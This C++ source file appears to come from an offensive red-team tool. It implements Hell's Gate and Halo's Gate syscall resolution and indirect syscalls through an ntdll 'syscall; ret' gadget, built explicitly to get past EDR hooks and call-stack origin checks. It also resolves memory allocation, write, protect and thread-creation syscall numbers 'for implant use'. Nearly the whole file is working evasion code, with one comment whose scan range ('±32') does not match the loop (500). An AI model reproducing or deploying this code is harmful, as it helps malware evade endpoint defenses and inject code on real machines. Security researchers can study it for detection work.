// Direct & Indirect Syscalls — MITRE T1106
//
// Direct syscalls:   assembled stub contains 'syscall' instruction itself.
//                    The CPU enters ring 0 from implant memory — EDR stack
//                    origin checks will flag this as suspicious.
//
// Indirect syscalls: resolve the SSN (System Service Number) dynamically
//                    from in-memory ntdll, locate a 'syscall; ret' gadget
//                    inside ntdll, set up rax/r10, then JMP to the gadget.
//                    The syscall executes from a legitimate ntdll address,
//                    defeating call-stack origin checks.
//
// Reference: SysWhispers (@Jackson_T), Hell's Gate / Halo's Gate (am0nsec)

#include "common.h"
#include <cstring>

#ifdef _M_X64
extern "C" NTSTATUS ChimeraDirectSyscall(DWORD ssn, ...);
extern "C" NTSTATUS ChimeraIndirectSyscall(DWORD ssn, PVOID gadget, ...);
#endif

// ── Dynamic SSN extraction (Hell's Gate style) ──────────────────────────────
// Walk ntdll EAT, find the Zw*/Nt* function, read first bytes. Standard
// unhooked stub is: 4C 8B D1 B8 XX XX 00 00  (mov r10, rcx; mov eax, SSN)
// If EDR has hooked with JMP, we detect it and search adjacent functions
// for still-clean SSNs (Halo's Gate).
static DWORD get_ssn(const char* func_name) {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    if (!hNtdll) return 0;

    BYTE* pFunc = reinterpret_cast<BYTE*>(GetProcAddress(hNtdll, func_name));
    if (!pFunc) return 0;

    // Clean stub: 4C 8B D1 B8 <SSN_LO> <SSN_HI> 00 00
    if (pFunc[0] == 0x4C && pFunc[1] == 0x8B && pFunc[2] == 0xD1 && pFunc[3] == 0xB8) {
        DWORD ssn = *reinterpret_cast<DWORD*>(pFunc + 4);
        return ssn;
    }

    // Hooked — scan ±32 functions for adjacent clean SSN (Halo's Gate)
    ch_warn("%s appears hooked. Attempting Halo's Gate SSN recovery...", func_name);
    for (int offset = 1; offset <= 500; ++offset) {
        for (int sign : {+1, -1}) {
            BYTE* probe = pFunc + (sign * offset * 0x20);
            if (probe[0] == 0x4C && probe[1] == 0x8B && probe[2] == 0xD1 && probe[3] == 0xB8) {
                DWORD adj_ssn = *reinterpret_cast<DWORD*>(probe + 4);
                // Calculate the target SSN by stepping back toward original
                return adj_ssn + (sign > 0 ? -offset : +offset);
            }
        }
    }
    return 0;
}

// Find a 'syscall; ret' gadget inside ntdll .text
static PVOID find_syscall_gadget() {
    HMODULE hNtdll = GetModuleHandleA("ntdll.dll");
    PIMAGE_SECTION_HEADER text = ch_find_section(hNtdll, ".text");
    if (!text) return nullptr;

    BYTE* start = reinterpret_cast<BYTE*>(hNtdll) + text->VirtualAddress;
    DWORD size = text->Misc.VirtualSize;

    // 0F 05 C3  =  syscall; ret
    for (DWORD i = 0; i + 2 < size; ++i) {
        if (start[i] == 0x0F && start[i + 1] == 0x05 && start[i + 2] == 0xC3) {
            return start + i;
        }
    }
    return nullptr;
}

static int test_syscall(const char* mode) {
#ifndef _M_X64
    ch_warn("Direct/indirect syscalls implemented for x64 only in this build.");
    return 1;
#else
    DWORD ssn = get_ssn("NtDelayExecution");
    if (!ssn) { ch_err("Could not resolve SSN for NtDelayExecution"); return 1; }
    ch_info("NtDelayExecution SSN: 0x%lX", (unsigned long)ssn);

    LARGE_INTEGER delay;
    delay.QuadPart = -10000000LL;  // 1 second (negative = relative)

    NTSTATUS status;
    if (std::strcmp(mode, "indirect") == 0) {
        PVOID gadget = find_syscall_gadget();
        if (!gadget) { ch_err("No syscall gadget found"); return 1; }
        ch_info("Syscall gadget @ %p", gadget);
        status = ChimeraIndirectSyscall(ssn, gadget, FALSE, &delay);
    } else {
        status = ChimeraDirectSyscall(ssn, FALSE, &delay);
    }

    if (status == 0) {
        ch_ok("Syscall (%s) executed. NtDelayExecution returned STATUS_SUCCESS.", mode);
        return 0;
    }
    ch_err("Syscall returned 0x%lX", (unsigned long)status);
    return 1;
#endif
}

int cmd_syscalls(int argc, char** argv) {
    const char* mode = "indirect";
    bool test = false;
    for (int i = 1; i < argc; ++i) {
        if (std::strcmp(argv[i], "--mode") == 0 && i + 1 < argc) mode = argv[++i];
        else if (std::strcmp(argv[i], "--test") == 0) test = true;
        else if (std::strcmp(argv[i], "--help") == 0) {
            printf("Usage: chimera syscalls [--mode direct|indirect] [--test]\n");
            printf("  --mode direct    — syscall executed from implant memory\n");
            printf("  --mode indirect  — jump to ntdll-hosted syscall gadget (default, stealthier)\n");
            printf("  --test           — perform a benign NtDelayExecution syscall to validate\n");
            return 0;
        }
    }

    if (test) return test_syscall(mode);

    ch_info("Syscall mode: %s", mode);
    DWORD ssn_alloc = get_ssn("NtAllocateVirtualMemory");
    DWORD ssn_write = get_ssn("NtWriteVirtualMemory");
    DWORD ssn_prot  = get_ssn("NtProtectVirtualMemory");
    DWORD ssn_thrd  = get_ssn("NtCreateThreadEx");

    ch_info("Resolved SSNs (for implant use):");
    ch_info("  NtAllocateVirtualMemory  = 0x%lX", (unsigned long)ssn_alloc);
    ch_info("  NtWriteVirtualMemory     = 0x%lX", (unsigned long)ssn_write);
    ch_info("  NtProtectVirtualMemory   = 0x%lX", (unsigned long)ssn_prot);
    ch_info("  NtCreateThreadEx         = 0x%lX", (unsigned long)ssn_thrd);

    PVOID gadget = find_syscall_gadget();
    if (gadget) ch_info("  ntdll syscall gadget     = %p", gadget);

    ch_ok("SSN resolution complete. Ready for syscall-based implant use.");
    ch_info("Run with --test to execute a benign syscall as a sanity check.");
    return 0;
}
